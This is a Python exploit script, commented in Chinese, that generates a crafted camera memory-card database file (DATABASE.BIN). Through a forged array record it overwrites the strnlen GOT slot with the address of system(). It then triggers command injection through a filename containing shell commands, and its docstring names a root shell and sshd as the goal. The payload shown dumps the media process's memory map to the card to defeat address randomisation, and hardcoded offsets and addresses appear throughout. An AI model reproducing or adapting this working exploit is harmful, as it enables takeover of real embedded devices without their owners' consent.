#!/usr/bin/env python3
"""M5 卡 DB — 数组记录写原语版（k=1）。

链路（repair 入口全链）:
  Load(位图/校验和自洽) → RepairM4Inconsistencies → GetRootSet(rec[0]&0xf==0, rec[7]&0xf==2)
  → Select(restore: 0xd1=触发路径+片段号注入, 0x618=数组记录32B原文)
  → GetRecordInfo(真机解析触发MP4) → sub_187830(片段62) → Update → ConvW:
    ① CreateBinary(40B电影参数) @HINT   → libmpr+0x429950 (.got.plt 无害带)
    ② CreateArrayBinary(32B=ri+0x618) @HINT+1 → 数据[1..8]=system指针 落 strnlen@got(0x42d4b0)
    ③ sub_1f25f0(0xd1) 首指令 strnlen(ri+0xd1) → GOT已是system → system("A:/触发路径")
       触发路径含 ";命令;" → mkdir/mount/cd/. m → p2:/m → m5boot.sh → root shell + sshd

设备参数: delta=0x61de8000(10/12), libc=0x7ff7612000(8/11), system=0x7ff7652598
几何: R=15187, slot=108401, HINT=108400, count=108416, 池=108416*15187≈1.57GB(<已证1.65GB)
  108401*15187 = 0x622054a3 = delta+0x42d4b0-0x10000-0xc-1  (数组数据[1]对准 GOT 槽首字节)
"""
import struct, sys
sys.path.insert(0, '.')
import gen_db

R, SLOT, HINT = 15187, 108401, 108400
COUNT = ((SLOT + 2) >> 6) * 64 + 64          # 108416
SYSTEM = 0x7ff7652598
DELTA = 0x61de8000
assert SLOT * R == (DELTA + 0x42d4b0 - 0x10000 - 0xc - 1), hex(SLOT * R)
assert R % 2 == 1 and COUNT * R < 1_700_000_000

# v7 载荷: 记录串不再对应真实文件(v6 起配对靠 C0062.MP4/XML+记录标志, 触发文件无需存在),
# 故无 exFAT 文件名限制, 可用斜杠。目标: 首次命中即导出媒体进程(/proc/$PPID)的完整内存布局
# 到卡上 P 文件 → 消掉 delta/libc 未知, 后续卡全部确定性; reboot=保底执行信号。
TRIG_NAME = "C0062;d=$(grep -m1 exf /proc/mounts|cut -d\x27 \x27 -f3);cp /proc/$PPID/maps $d/P;cp /proc/$PPID/maps ./P;sync;echo 0062.MP4"
CLIP_DIR = "/PRIVATE/M4ROOT/CLIP"
MAIN = f"{CLIP_DIR}/{TRIG_NAME}".encode()
assert len(MAIN) + 3 <= 148, len(MAIN)
assert MAIN[-8:-4] == b"0062", "尾部 0062 让 restore 注入无操作"

# 数组记录数据 32B: [1..8] = system 指针小端 8 字节（数组数据无字符串 NUL 约束）
ARR = bytearray(0x20)
ARR[0] = 0x41
ARR[1:9] = SYSTEM.to_bytes(8, 'little')      # 98 25 65 f7 7f 00 00 00
ARR[9:32] = b'\x5a' * 23                      # 落 GOT 邻槽(SECVLT_get_attr 等, 窗口内不被调用)

def build():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)
    for i in (0, 1, 2, 4):                     # 位图: 空串/电影记录/触发路径/数组记录
        img[0x4000 + (i >> 3)] |= 1 << (i & 7)

    def put(idx, rtype, data, extra=b''):
        off = 0x10000 + idx * R
        img[off] = rtype & 0xf
        img[off + 4:off + 8] = (0x02180000 if rtype == 0 else 0xffffffff).to_bytes(4, 'little')
        img[off + 8:off + 10] = ((len(data) << 1) | 1).to_bytes(2, 'little')
        img[off + 10:off + 10 + len(data)] = data
        img[off + 10 + len(data):off + 10 + len(data) + len(extra)] = extra
        struct.pack_into('<H', img, off + 0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    put(0, 1, b'')                             # 空串（惯例）
    put(2, 1, MAIN)                            # 触发路径模板（0062 区对齐 → 注入无操作）

    # idx1: 电影根记录 (type0, contentType=2)
    off = 0x10000 + R
    rec = bytearray(0xa0)
    rec[0] = 0
    rec[4:8] = (0x02180000).to_bytes(4, 'little')
    rec[8:10] = ((0x51) << 1 | 1).to_bytes(2, 'little')
    struct.pack_into('<H', rec, 0xe, 62 << 2)  # ri[0x1a]=62 → sub_187830 门槛 + 0062 注入
    struct.pack_into('<H', rec, 0x50, 2)       # 0xd0 主路径 → 串 idx2
    struct.pack_into('<H', rec, 0x52, 2)       # 0x1d7 NRT→串 idx2(同一触发串): 槽循环 NRT 先于 MAIN,
                                               # 写槽后第一笔 strnlen 实参=触发串(PRM4 不再覆盖为 XML 路径)
    struct.pack_into('<H', rec, 0x54, 2)       # 0x2de THM→串 idx2: 记录声称有缩略图而卡上无 THMBNL/C0062T01.JPG
                                               # → PRM4 槽失配(w28,0xdf2d8→0xdf2dc)→Update, 不依赖只读位透传;
                                               # 修复=清 THM 标志, NRT 触发串不受影响
    struct.pack_into('<H', rec, 0x5a, 4)       # 数组链接 → idx4
    rec[0x5f:0x7f] = b'\x11' * 32              # UMID 源字节
    img[off:off + 0xa0] = rec
    struct.pack_into('<H', img, off + 0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    # idx4: 数组记录 (type3, BinaryRecordType=2, 尺寸0x20, 数据@+0xc)
    aoff = 0x10000 + 4 * R
    arr = bytearray(0x40)
    arr[0] = 3; arr[4] = 2; arr[5] = 0x20
    arr[0xc:0x2c] = ARR
    img[aoff:aoff + 0x40] = arr
    struct.pack_into('<H', img, aoff + 0x9e, gen_db.calc_checksum(img, aoff, 0x9e) % gen_db.MOD_REC)

    for i in range(15):
        struct.pack_into('<I', img, 0x7c00 + 4 * i, gen_db.calc_checksum(img, 0x4000 + i * 0x400, 0x400) % gen_db.MOD_HDR)
    for cko, s, l in ((0x3FFC, 0, 0x3FFC), (0x7FFC, 0x7C40, 0x3BC), (0xBFFC, 0x8000, 0x3FFC), (0xFFFC, 0xC000, 0x3FFC)):
        struct.pack_into('<I', img, cko, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

if __name__ == "__main__":
    img = build()
    open("DATABASE.BIN", 'wb').write(img)
    print(f"DATABASE.BIN written ({len(img)} bytes), R={R} slot={SLOT} hint={HINT} count={COUNT}")
    print(f"pool = {COUNT * R / 1e9:.2f} GB")
    print(f"trigger filename: {TRIG_NAME!r} (len={len(TRIG_NAME)})")
    print(f"array data[1:9] = {ARR[1:9].hex()} → strnlen@got = system")
